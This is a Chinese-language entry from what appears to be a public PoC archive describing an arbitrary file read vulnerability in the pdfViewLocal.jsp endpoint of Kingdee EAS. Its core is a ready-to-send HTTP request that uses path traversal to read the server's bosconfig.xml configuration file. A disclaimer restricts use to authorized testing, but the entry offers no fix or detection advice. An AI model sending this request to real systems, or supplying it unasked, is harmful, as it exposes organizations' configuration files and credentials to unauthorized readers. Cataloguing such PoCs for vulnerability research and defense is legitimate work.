---
title: 金蝶 EAS /easweb/cp/dm/pdfViewLocal.jsp 文件读取漏洞
cve: ''
severity: 高危
type: 文件读取
vendor: 金蝶
product: 金蝶EAS
published: '2026-03-13'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/Mc_iPPBdJYMoftOesYnCWph4JJAKAyishLcyqzFNASpzBgFG7YwllGb-XLgjdS-BVRxFwIMNc-wZv61SkCY8l2caNXVYMBa9RL0PUwes76FiQsPrqiNL
references:
- https://github.com/zan8in/pocwiki/blob/main/%E9%87%91%E8%9D%B6EAS_pdfviewlocal%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/qq_36618918/article/details/135458108
---

# 金蝶 EAS /easweb/cp/dm/pdfViewLocal.jsp 文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Mc_iPPBdJYMoftOesYnCWph4JJAKAyishLcyqzFNASpzBgFG7YwllGb-XLgjdS-BVRxFwIMNc-wZv61SkCY8l2caNXVYMBa9RL0PUwes76FiQsPrqiNL) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：文件读取
- **影响产品**：金蝶EAS
- **收录日期**：2026-03-13
- **PoC 状态**：Public

## 描述

金蝶EAS 为集团型企业提供功能全面、性能稳定、扩展性强的数字化平台.金蝶EAS /easweb/cp/dm/pdfViewLocal.jsp 接口存在任意文件读取漏洞，未经授权的攻击者通过该漏洞读取任意文件，获取系统敏感信息。

## PoC

```http
GET /easweb/cp/dm/pdfViewLocal.jsp?path=../config/bosconfig.xml HTTP/1.1
```

独立文件：[`pocs/2026/2026_金蝶-eas-easweb-cp-dm-pdfviewlocal-jsp-文件读取漏洞.http`](../../pocs/2026/2026_金蝶-eas-easweb-cp-dm-pdfviewlocal-jsp-文件读取漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://github.com/zan8in/pocwiki/blob/main/%E9%87%91%E8%9D%B6EAS_pdfviewlocal%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/qq_36618918/article/details/135458108
